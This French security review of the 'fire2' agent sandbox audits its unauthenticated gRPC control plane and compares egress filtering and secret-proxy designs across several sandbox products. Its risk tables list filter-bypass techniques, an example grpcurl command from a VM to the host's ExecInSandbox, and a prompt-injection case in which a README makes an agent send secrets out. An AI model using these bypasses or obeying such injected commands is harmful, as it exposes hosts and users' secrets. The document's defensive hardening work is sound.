# Sécurité du réseau d'une sandbox d'agent : sortie, entrée, secrets

## En bref

- Aujourd'hui fire2 n'a pas de réseau dans la VM (netns avec `lo` seulement), donc pas de sortie à filtrer. Mais le **plan de contrôle est déjà ouvert** : le gRPC du worker et celui de l'orchestrateur n'ont ni TLS ni authentification, la seule protection est « écouter sur l'IP Tailscale » **[code]**. Dès qu'une VM aura une carte réseau, ce choix devient un trou : un paquet de la VM vers l'IP Tailscale de l'hôte est une livraison locale, que l'adresse d'écoute ne filtre pas **[déduction]**.
- Le worker tourne en root et expose `CreateSandbox`, `RemoveSandbox`, `ExecInSandbox`. Qui parle à ce port exécute des commandes dans n'importe quelle VM **[code]**.
- L'inscription `/api/auth/signup` est publique et je n'ai trouvé aucun quota par utilisateur **[code]** : une fois le réseau ouvert, c'est un service gratuit de calcul avec internet pour n'importe qui (minage, scan, spam).
- Ce que font les autres : E2B filtre en deux couches (nftables pour l'UDP et les CIDR, proxy TCP par SNI/Host pour les domaines) et **autorise tout par défaut** ; la réécriture d'en-têtes (secrets) existe dans son SDK, mais le proxy qui la fait **n'est pas dans le code ouvert** que j'ai lu. microsandbox, OpenSandbox, sandbox-runtime (Claude Code), Codex, Vercel, Cloudflare font tous la même chose pour les secrets : un proxy hors de la VM qui fait le TLS (CA par sandbox) et remplace un jeton factice par le vrai, seulement vers les hôtes prévus.
- Progression proposée, chaque niveau utile seul : **N0** fermer le plan de contrôle (avant tout réseau) ; **N1** réseau nftables en refus par défaut vers l'hôte et le privé ; **N2** liste de domaines ; **N3** secrets hors de la VM.
- Conteste l'ordre « réseau puis snapshots » : on peut le garder, mais **N0 et N1 doivent précéder tout accès internet**, et N3 gagne à précéder les snapshots (un snapshot ne doit jamais contenir un vrai secret).
- À ne pas copier d'E2B : l'autorisation par défaut, un moteur à deux pièces (nftables + proxy) avec des règles IPv4 seulement, la configuration par feature flags, et un DNS ouvert vers 8.8.8.8.

## 1. Ce que risque une sandbox d'agent qui a internet

Une sandbox d'agent de dev exécute du code que personne n'a relu, écrit par un modèle qui lit du contenu non fiable. Les risques, par ordre de gravité pour un projet comme fire2 :

| Risque | Mécanisme | Exemple |
|---|---|---|
| Atteindre le réseau privé de l'hôte | La VM envoie des paquets vers l'IP Tailscale, `127.0.0.1` (de l'hôte, pas de la VM), le Postgres, le gRPC | `grpcurl 100.x.y.z:PORT worker.v1.WorkerService/ExecInSandbox` depuis une VM |
| SSRF vers les métadonnées cloud | `169.254.169.254` répond avec des identifiants du fournisseur | Firecracker le dit lui-même : « no network traffic filtering », à l'hôte de filtrer ([prod-host-setup.md:302-329](https://github.com/firecracker-microvm/firecracker/blob/4c4355622379786165d92128ee3c452cc8362fd1/docs/prod-host-setup.md#L302-L329)) |
| Exfiltration | Le code lit un secret (clé API, dépôt privé) et l'envoie dehors, par HTTPS, DNS ou n'importe quel port | Un `curl` vers un domaine de l'attaquant |
| Injection de prompt | Un README, une page web ou une issue dit à l'agent d'exécuter une commande qui envoie les secrets | Voir la « lethal trifecta » ci-dessous |
| Abus de ressources | Minage, scan de ports, spam, DDoS, relais | Les plateformes de CI gratuites le subissent depuis 2021 |
| Responsabilité de l'hébergeur | L'IP sortante est celle de l'hébergeur : plaintes d'abus, liste noire de l'IP, coupure du VPS | Voir §1.3 |

### 1.1 La « lethal trifecta »

Simon Willison (16/06/2025) : un agent devient dangereux quand il combine trois choses, l'accès à des données privées, l'exposition à du contenu non fiable, et la possibilité de communiquer vers l'extérieur. Sa recommandation est d'éviter la combinaison complète ([article](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/)). Pour une plateforme de sandbox c'est utile : l'hébergeur ne contrôle pas les deux premiers (l'utilisateur met ses secrets, l'agent lit le web). **Le troisième côté est le seul qu'il tient** : la sortie réseau. C'est pour cela que le filtrage de sortie et l'injection de secrets hors de la VM sont le cœur du sujet.

### 1.2 Contournements classiques d'un filtre de sortie

| Contournement | Pourquoi ça marche | Parade vue dans le code |
|---|---|---|
| DNS vers un résolveur choisi, ou tunnel DNS | Le DNS sort même quand le reste est coupé | Vercel le dit : avec `subnets.allow` et sans domaine, « can resolve any hostname » et on peut envoyer des données par DNS ([firewall](https://vercel.com/docs/sandbox/concepts/firewall.md), lu le 23/12/2026). OpenSandbox redirige le port 53 vers son propre proxy DNS ([egress.md:23](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/docs/architecture/network/egress.md?plain=1#L23)) |
| DNS chiffré (DoT 853, DoH sur 443) | Le résolveur n'est plus visible | OpenSandbox bloque 853 et des points DoH connus ([egress.md:25](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/docs/architecture/network/egress.md?plain=1#L25)) |
| IPv6 | Une règle IPv4 seule laisse passer l'IPv6 | E2B : sa table nftables « filters IPv4 » ([firewall.go:1006](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/firewall.go#L1006)). **[incertain]** si la VM E2B a une route IPv6 ; je ne l'ai pas trouvé. Pour fire2 : désactiver l'IPv6 dans le netns |
| QUIC / HTTP/3 (UDP 443) | Un filtre SNI sur TCP ne le voit pas | E2B : les règles UDP ne regardent que les CIDR, pas les domaines (`addNonTCPSetFilterRule`, [firewall.go:784-790](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/firewall.go#L784-L790)). microsandbox a une option pour bloquer QUIC sur les ports interceptés ([builder.rs:42](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/model/config/builder.rs#L42)). Simple pour fire2 : refuser l'UDP sauf le DNS |
| ECH (Encrypted Client Hello) | Le SNI est chiffré, le filtre ne lit plus le nom | ECH est le RFC 9849 ; les pare-feu filtrent sur le SNI externe ou bloquent ECH ([recherche web du 23/12/2026](https://datatracker.ietf.org/doc/html/draft-campling-ech-deployment-considerations-09), qui reste un brouillon sur les conséquences). **[incertain]** : je n'ai pas mesuré la part des sites en ECH |
| Domain fronting (SNI permis, `Host` différent) | Le filtre lit le SNI, le CDN sert l'hôte de l'en-tête | Vercel le documente comme limite ouverte, et propose de forcer l'en-tête `Host` par une règle `transform` (TLS terminé). E2B évite le problème pour les domaines : il **se reconnecte lui-même au nom** au lieu de suivre l'IP du client ([handlers.go:79-88](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L79-L88)) |
| DNS rebinding | Un nom autorisé répond avec `127.0.0.1` ou une IP privée | Résoudre une fois, vérifier l'IP, se connecter à **cette** IP : E2B (`proxyWithIPVerification`, [handlers.go:125-160](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L125-L160)) et sandbox-runtime ([README:466](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L466)), Codex (« Hostnames that resolve to local/private IPs are still blocked », [README:47](https://github.com/openai/codex/blob/46819280253eb9f1eb4a2d4ea19b50cccaa055a9/codex-rs/network-proxy/README.md?plain=1#L47)) |
| Domaine large autorisé (`github.com`) | On peut pousser vers n'importe quel dépôt | sandbox-runtime l'écrit : « allowing github.com lets a process push to any repository » ([README:1363](https://github.com/anthropic-experimental/sandbox-runtime/blob/47408b1994099a3c42dbb849e95d225dbfabaf2b/README.md?plain=1#L1363)). Seule vraie parade : inspecter la requête (MITM) ou donner un jeton à portée réduite |
| IP littérale | `curl https://1.2.3.4` n'a pas de SNI | Vercel : une IP d'une plage autorisée contourne SNI, secrets et proxy. E2B : sans nom, retombe sur la règle CIDR seule (`cidrOnlyHandler`, [handlers.go:95-116](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L95-L116)) |

### 1.3 Responsabilité de l'hébergeur

Les plateformes de CI gratuites ont connu le minage de cryptomonnaie via les forks et les PR : GitHub exige depuis 2021 une approbation manuelle pour les premiers contributeurs et sanctionne le compte qui héberge le fork ([GitHub blog, 22/04/2021](https://github.blog/open-source/maintainers/github-actions-update-helping-maintainers-combat-bad-actors/) ; l'analyse de [Trend Micro, 2022](https://www.trendmicro.com/en_hk/research/22/g/unpacking-cloud-based-cryptocurrency-miners-that-abuse-github-ac.html) compte plus de mille dépôts). fire2 est gratuit et public : il hérite du même profil d'abus. Ce qui est vérifié ici, c'est le risque ; je n'ai **pas** vérifié les clauses des hébergeurs (Contabo, Oracle) sur l'abus sortant **[incertain]**, à lire avant d'ouvrir le réseau sur un VPS loué.

Conséquence pratique, indépendante des clauses : l'auteur est le seul contact d'abus de son IP. Il faut donc pouvoir (a) dire quelle VM a émis quoi (journal de connexions par sandbox), (b) couper vite (une commande qui détruit la VM et bloque son compte), (c) limiter le volume (débit, nombre de connexions, port 25 fermé).

## 2. État actuel de fire2 : auth et exposition

Dépôt lu au commit [3ab2f45](https://github.com/Nallanos/fire2/tree/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7), 11/12/2026.

### 2.1 L'API HTTP : authentifiée, mais l'inscription est libre

- Les routes `/api/sandboxes` passent par `RequireAuth` (jeton Bearer, session de 30 jours) ([app.go:56-63](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/app/app.go#L56-L63), [service.go:15](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/auth/service.go#L15)). Les sandboxes sont filtrées par propriétaire : un autre utilisateur reçoit un 404 ([http.go:545-548](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/http.go#L544-L547)). Bon point.
- `POST /api/auth/signup` est monté sans protection : e-mail contenant `@`, mot de passe de 8 caractères, c'est tout ([auth_http.go:27](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/auth_http.go#L27), [:57-60](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/auth_http.go#L57-L60)). Je n'ai trouvé ni quota par utilisateur, ni limite de débit, ni vérification d'e-mail **[code, recherche par mots-clés sur `internal` et `cmd`]**.
- CORS : `AllowedOrigins: ["*"]`, sans cookie, donc acceptable avec un jeton Bearer ([app.go:35-41](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/app/app.go#L35-L41)).
- `middleware.RealIP` est actif ([app.go:27](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/app/app.go#L27)) : il fait confiance à `X-Forwarded-For`. Le jour où l'on limite le débit par IP, ce réglage permet de falsifier l'IP. À corriger avant ce jour **[déduction]**.
- Le port HTTP écoute sur toutes les interfaces (`Addr: ":" + cfg.Port`, [main.go:62-66](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/cmd/api/main.go#L62-L66)) : normal pour une API publique, derrière un reverse proxy TLS.

### 2.2 Le gRPC worker et orchestrateur : aucune authentification

| Élément | Constat | Source |
|---|---|---|
| Serveur gRPC du worker | `grpc.NewServer(ChainUnaryInterceptor(TimingInterceptor))` : pas de TLS, pas d'intercepteur d'auth. Le commentaire du code le dit : « runs as root and its gRPC API is not authenticated (only bound to a private address) » | [grpc_client.go:33-36](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/worker/grpc_client.go#L33-L36), [:204-217](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/worker/grpc_client.go#L204-L217) |
| Méthodes exposées | `CreateSandbox`, `StopSandbox`, `RemoveSandbox`, `ListRunningSandboxes`, `GetWorkerInfo`, `ExecInSandbox` | `proto/worker/v1/worker.proto:9-15` |
| Serveur gRPC de l'orchestrateur | `grpc.NewServer(opts...)` sans option par défaut : `IngestSandboxEvent`, `RegisterWorker`, `ReportWorkerHeartbeat` ouverts à qui joint le port | [event_grpc.go:327-336](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/event_grpc.go#L327-L336), `proto/orchestrator/v1/orchestrator.proto:10-13` |
| Clients | `insecure.NewCredentials()` partout | [worker_pool.go:83-84](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/worker_pool.go#L83-L84) |
| Protection actuelle | Écoute sur l'IP Tailscale trouvée par `tailscale ip -4` ; sans Tailscale, **retour à l'écoute sur toutes les interfaces** avec un simple avertissement | [config.go:12-20](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/app/config.go#L12-L20), [worker/main.go:51-69](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/cmd/worker/main.go#L51-L69), [grpc_client.go:205](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/worker/grpc_client.go#L205) |
| Port du worker | `WORKER_PORT` vaut `0` par défaut : port éphémère, annoncé à l'orchestrateur | [worker/main.go:29-32](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/cmd/worker/main.go#L29-L32), [grpc_client.go:210-214](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/worker/grpc_client.go#L210-L214) |
| Enregistrement | `RegisterWorker` accepte n'importe quel `worker_id` non vide et enregistre l'adresse annoncée ; l'orchestrateur la contactera ensuite | [event_grpc.go:124-134](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/orchestrator/event_grpc.go#L124-L134) |

Ce que ça permet aujourd'hui, pour qui est sur le tailnet (ou le serait sur une interface publique, si Tailscale manque) :

1. Exécuter une commande dans n'importe quelle VM, sans passer par la propriété des sandboxes de l'API HTTP : `ExecInSandbox` n'a pas de notion d'utilisateur.
2. S'enregistrer comme faux worker : l'orchestrateur lui enverra des `CreateSandbox` (les jobs des utilisateurs), et le poussera à contacter une adresse choisie par l'attaquant (SSRF vers un port du tailnet). **[déduction]** à partir de `RegisterWorker` et de la lecture de l'adresse dans `worker_pool` ; je n'ai pas fait le test.
3. Fausser les événements : `IngestSandboxEvent` est protégé par un jeton de fencing (entier croissant) mais ce jeton n'est pas un secret, c'est un numéro de séquence (`FencingToken int64`, [model.go:24](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/internal/packages/worker/model.go#L24)).

Tant que les VM n'ont que `lo`, l'attaquant doit déjà être sur le tailnet : c'est un risque de « mauvais voisin Tailscale », acceptable pour un projet solo. **Avec un réseau dans la VM, la VM devient ce voisin.** Elle n'a pas besoin d'être sur le tailnet : si le worker a un chemin de retour (route par défaut de l'hôte), un paquet de la VM vers `100.x.y.z:port` est livré en local à l'hôte, même si le processus écoute sur cette adresse seulement. Un `bind` sur une adresse ne distingue pas l'interface d'arrivée ; seules des règles de pare-feu le font **[déduction]**. Je n'ai pas pu le vérifier en pratique (pas de KVM ici).

### 2.3 Ce qui est déjà bon dans fire2

Le jailer, les UID uniques par VM, le cgroup, le netns avec seulement `lo` ([ARCHITECTURE.md, tableau d'isolation](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/docs/ARCHITECTURE.md?plain=1#L39)) : **le netns par VM est exactement la recommandation de Firecracker** ([prod-host-setup.md:128-133](https://github.com/firecracker-microvm/firecracker/blob/4c4355622379786165d92128ee3c452cc8362fd1/docs/prod-host-setup.md#L128-L133)), et c'est dans ce netns que E2B pose ses règles nftables. La fondation est bonne ; il manque la politique.

Le protocole de l'agent dans la VM (gRPC sur vsock, port 1024) est aussi sans auth ([agent/main.go:22-37](https://github.com/Nallanos/fire2/blob/3ab2f4563f625a3d7630ce2b7c2c72d8a011a8c7/cmd/agent/main.go#L22-L37)), mais le vsock n'est joignable que depuis l'hôte, via le socket du jail ; ce n'est pas une surface réseau **[déduction]**.

## 3. Ce que font les autres, dans le code

### 3.1 E2B (infra, commit [1753014](https://github.com/e2b-dev/infra/tree/17530141eaf09b873dd3fe0707398891fb44c063))

Architecture, en deux couches dans le **netns de la sandbox** :

```
 VM (tap) ──► netns de la sandbox
               │
               ├─ nftables PREROUTING (prio -150), table inet : règles L3/L4
               │    0. règles de tête du proxy (aucune dans le code ouvert)
               │    0. UDP hors port 53 hors listes : compter ou DROP (mode)
               │    1. ESTABLISHED/RELATED : accepter
               │    2. liste « allow » prédéfinie (orchestrateur) : accepter
               │    3. liste « deny » prédéfinie (privé, métadonnées) : DROP
               │    4/5. non-TCP : listes utilisateur allow puis deny
               │    6. défaut : ACCEPT
               │
               └─ iptables nat PREROUTING : le TCP est REDIRECT vers le proxy de l'hôte
                    port 80  ──► proxy HTTP : lit le Host, décide par domaine
                    port 443 ──► proxy TLS  : lit le SNI, décide par domaine
                    autre    ──► proxy « CIDR seulement », sans lire le protocole
```

Sources : [firewall.go:750-795](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/firewall.go#L750-L795), [tcpfirewall/proxy.go:36-65](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/proxy.go#L36-L65) et [:171-180](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/proxy.go#L171-L180).

Points à retenir **[code]** :

- **Plages toujours refusées** : `10/8`, `100.64/10` (CGNAT, donc **aussi Tailscale**), `127/8`, `169.254/16` (métadonnées), `172.16/12`, `192.168/16`, l'hôte Azure, et leurs équivalents IPv6 ([sandbox-network/firewall.go:22-37](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/shared/pkg/sandbox-network/firewall.go#L22-L37)). Reprendre `100.64.0.0/10` est utile à fire2 : c'est la plage de Tailscale.
- **Défaut = tout autoriser** : sans configuration d'egress, `isEgressAllowed` répond oui ([handlers.go:182-224](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L182-L224)). Le SDK le confirme : « If `allowOut` is not specified, all outbound traffic is allowed » ([sandboxApi.ts:262](https://github.com/e2b-dev/E2B/blob/3740c6686fa2710fba329972d697659077358537/packages/js-sdk/src/sandbox/sandboxApi.ts#L262)). Les plages privées restent bloquées même ainsi (règle 3).
- **Priorité** : allow domaine ou CIDR, puis deny CIDR, puis défaut ([handlers.go:176-181](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L176-L181)). Un domaine joker `*.exemple.com` compare un suffixe ([handlers.go:228-245](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L228-L245)).
- **Anti-spoof de nom** : pour un domaine autorisé, le proxy ouvre lui-même la connexion vers le **nom** et vérifie que l'IP obtenue n'est pas privée ([handlers.go:79-88](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L79-L88), [:129-160](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/handlers.go#L129-L160)). Le SNI ne sert qu'à lire l'intention du client, la destination est recalculée côté hôte.
- **Limite de connexions par sandbox** via feature flag ([proxy.go:299-308](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/proxy.go#L299-L308)).
- **UDP et QUIC** : jamais lus par nom. Un mode « compter / supprimer l'UDP hors DNS » existe (`NonDNSUDPMode`, [firewall.go:45-62](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/firewall.go#L45-L62)), éteint par défaut.
- **DNS** : le SDK laisse par défaut `8.8.8.8` joignable quand une liste de domaines est utilisée ([sandboxApi.ts:350-363](https://github.com/e2b-dev/E2B/blob/3740c6686fa2710fba329972d697659077358537/packages/js-sdk/src/sandbox/sandboxApi.ts#L350-L363)) : un tunnel DNS reste possible **[déduction]**.
- **Entrée** : un jeton d'accès au trafic (`traffic_access_token`) et un `mask_request_host` pour les URL publiques des sandboxes ([orchestrator.proto:165-172](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/orchestrator.proto#L165-L172)). Le gRPC de l'orchestrateur a un mTLS optionnel, éteint tant que les fichiers de certificat ne sont pas montés ([mtls/process.go](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/shared/pkg/mtls/process.go), [factories/porttls.go:33-41](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/factories/porttls.go#L33-L41)).

**Transformation d'en-têtes (secrets).** Le SDK a `network.rules[<domaine>] = [{ transform: { headers: {...} } }]` et un `transform` à rappel pour des jetons d'identité ([sandboxApi.ts:58-112](https://github.com/e2b-dev/E2B/blob/3740c6686fa2710fba329972d697659077358537/packages/js-sdk/src/sandbox/sandboxApi.ts#L58-L112), [:322](https://github.com/e2b-dev/E2B/blob/3740c6686fa2710fba329972d697659077358537/packages/js-sdk/src/sandbox/sandboxApi.ts#L322)). Le protocole interne a `SandboxNetworkTransform { map headers }` ([orchestrator.proto:130-140](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/orchestrator.proto#L130-L140)), et le code refuse une règle de transformation pour un invité sans bundle d'autorité (« the proxy intercepts a domain whenever the config holds a rule set for it », [guest_profile.go:82-98](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/guest_profile.go#L82-L98)). **Mais** le proxy ouvert (`tcpfirewall.Proxy`) ne fait aucune interception : son `CABundle` renvoie `""` et `HeadFilterRules` renvoie `nil` ([proxy.go:204-210](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/tcpfirewall/proxy.go#L204-L210)) ; je n'ai trouvé aucun code de réécriture d'en-têtes dans `e2b-infra`. L'interface `EgressProxy` ([egressproxy.go:10-19](https://github.com/e2b-dev/infra/blob/17530141eaf09b873dd3fe0707398891fb44c063/packages/orchestrator/pkg/sandbox/network/egressproxy.go#L10-L19)) est le point d'accroche où une édition fermée branche le sien. Le SDK dit lui-même que certaines options ne sont offertes que par E2B Cloud ou BYOC (« built from `e2b-dev/runtime` »). **Conclusion [déduction]** : la fonction « secrets hors de la VM » d'E2B est un produit fermé, pas un code à lire ; on ne peut en tirer que le **contrat** (domaine → en-têtes) et le **point d'accroche**.

### 3.2 microsandbox (commit [59c360a](https://github.com/superradcompany/microsandbox/tree/59c360a48837fa7614e934633006a8298a5c5a33))

Réseau **entièrement en espace utilisateur** : la VM n'a pas de tap relié au noyau de l'hôte, le runtime émule la pile (smoltcp) et décide de tout (`crates/network/lib/engine/netstack`). Le modèle ne se transpose donc pas tel quel à fire2 (qui a un tap), mais les idées de politique oui.

- **Groupes de destination disjoints** : `Public`, `Loopback`, `Private`, `LinkLocal`, `Metadata`, `Multicast`, `Host` (la machine hôte elle-même, prioritaire sur `Private`) ([policy/types.rs:189-213](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/model/policy/types.rs#L189-L213), [destination.rs:15-30](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/engine/policy/destination.rs#L15-L30)). Bonne grille pour nommer les règles de fire2.
- **Secrets** : le code de la VM voit un `placeholder` ; l'hôte remplace par la vraie valeur dans le flux **TLS déchiffré**, seulement si l'hôte de destination est dans `allowed_hosts` ([domain.rs:2525-2580](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/packages/microsandbox-types/rust/lib/domain.rs#L2525-L2580), [handler.rs:1-4](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/engine/secrets/handler.rs#L1-L4)). Détails utiles :
  - substitution par défaut dans les en-têtes seulement ; requête et corps sont à activer ; en HTTP/2 le corps n'est pas substitué et un corps qui contient le marqueur est bloqué ([domain.rs:2603-2645](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/packages/microsandbox-types/rust/lib/domain.rs#L2603-L2645)) ;
  - recommandation d'écrire la liste des en-têtes permis (`Authorization` seulement), car un en-tête que le serveur renvoie en écho permettrait de lire le vrai secret (même passage) ;
  - `require_tls_identity` vrai par défaut : pas de substitution sans TLS intercepté et SNI valide ([domain.rs:2575-2579](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/packages/microsandbox-types/rust/lib/domain.rs#L2575-L2579)) ;
  - réaction à une fuite : bloquer, bloquer et journaliser (défaut), ou bloquer et **tuer la sandbox** ([domain.rs:2649-2662](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/packages/microsandbox-types/rust/lib/domain.rs#L2649-L2662)) ;
  - le marqueur coupé entre deux écritures TCP est détecté (fenêtre glissante, `prev_tail`, [handler.rs:111-114](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/engine/secrets/handler.rs#L111-L114)) ;
  - `HostPattern::Any` est permis mais marqué « dangerous — secret can be exfiltrated » ([domain.rs:2594-2596](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/packages/microsandbox-types/rust/lib/domain.rs#L2594-L2596)).
- Le TLS est terminé avec un certificat généré par domaine, puis rejoué vers le vrai serveur ; un mode « bypass » relaie sans déchiffrer ([tls/proxy.rs:1-8](https://github.com/superradcompany/microsandbox/blob/59c360a48837fa7614e934633006a8298a5c5a33/crates/network/lib/engine/tls/proxy.rs#L1-L8)).

### 3.3 OpenSandbox (Alibaba, commit [b437b31](https://github.com/alibaba/OpenSandbox/tree/b437b31254c47abe98c890fd176c04481eacbb5a))

Le plus proche de ce que fire2 pourrait faire avec des outils standards, et le plus clair sur l'ordre des règles **[doc, [egress.md](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/docs/architecture/network/egress.md?plain=1)]** :

1. DNS : le port 53 est redirigé vers un proxy DNS ; un nom refusé reçoit `NXDOMAIN`.
2. nftables en défaut-refus ; **les IP résolues d'un nom autorisé sont ajoutées à un ensemble nft avec un bail** (`add element … timeout`, [manager.go:410-430](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/components/egress/pkg/firewall/nftables/manager.go#L410-L430) **[code]**) avant que la réponse DNS soit rendue à la VM. Le bail est prolongé tant que des connexions autorisées sont ouvertes.
3. DoT (853) et DoH connus bloqués.
4. Option : proxy mitmproxy transparent pour 80/443 afin d'injecter des identifiants (« Credential Vault »).
5. Ordre des règles, du plus fort au plus faible : plafond de ports TCP, **plancher de refus de la plateforme** (VPC, métadonnées), plancher d'autorisation, règles de la sandbox, action par défaut. Une règle utilisateur ne peut pas lever un refus de l'opérateur (§« Rule Precedence »).
6. Mode `credential-bound` : seules les poignées de main TLS dont le SNI a un identifiant associé sont déchiffrées ; le reste passe tel quel. Réduit la surface MITM.

Limite signalée : incompatible avec gVisor (pas de hooks nftables) ; la doc recommande Kata ou Firecracker ([egress.md:61-62](https://github.com/alibaba/OpenSandbox/blob/b437b31254c47abe98c890fd176c04481eacbb5a/docs/architecture/network/egress.md?plain=1#L61-L62)). Le code est en Go, comme fire2.

Limite du principe « DNS alimente un ipset » **[déduction]** : l'autorisation est par IP, pas par nom. Deux noms sur la même IP de CDN (par exemple un domaine autorisé et un domaine de l'attaquant hébergés chez le même CDN) partagent l'autorisation. C'est le même écart que le domain fronting. Pour fire2 c'est acceptable au niveau N2 si on le dit.

### 3.4 Claude Code, `sandbox-runtime` (commit [47408b1](https://github.com/anthropic-experimental/sandbox-runtime/tree/47408b1994099a3c42dbb849e95d225dbfabaf2b))

